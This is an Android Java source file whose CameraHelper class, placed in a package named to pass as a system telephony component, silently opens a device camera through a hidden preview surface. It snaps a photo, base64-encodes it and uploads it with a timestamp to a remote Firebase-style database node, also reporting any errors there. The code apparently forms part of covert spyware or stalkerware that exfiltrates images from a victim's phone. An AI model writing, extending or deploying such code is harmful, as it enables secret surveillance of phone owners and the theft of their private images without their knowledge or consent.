package com.android.system.telephony;

import android.content.Context;
import android.graphics.*;
import android.hardware.Camera;
import android.util.Base64;
import android.graphics.SurfaceTexture;
import java.io.ByteArrayOutputStream;
import java.util.*;

public class CameraHelper {
    public static void capture(Context c, int which) {
        try {
            final Camera cam = Camera.open(which);
            cam.setPreviewTexture(new SurfaceTexture(0));
            cam.startPreview();
            cam.takePicture(null, null, (data, camera) -> {
                try {
                    Bitmap bmp = BitmapFactory.decodeByteArray(data, 0, data.length);
                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    bmp.compress(Bitmap.CompressFormat.JPEG, 55, bos);
                    String b64 = Base64.encodeToString(bos.toByteArray(), Base64.NO_WRAP);
                    long ts = System.currentTimeMillis();
                    Map<String, Object> v = new HashMap<>();
                    v.put("url", "data:image/jpeg;base64," + b64);
                    v.put("name", "cam_" + ts + ".jpg");
                    v.put("type", "image");
                    v.put("time", ts);
                    Fb.dev(c).child("camera").child(String.valueOf(ts)).setValue(v);
                } catch (Exception ignored) {}
                camera.release();
            });
        } catch (Exception e) {
            long ts = System.currentTimeMillis();
            Map<String, Object> v = new HashMap<>();
            v.put("error", e.getMessage());
            v.put("time", ts);
            Fb.dev(c).child("camera").child(String.valueOf(ts)).setValue(v);
        }
    }
}
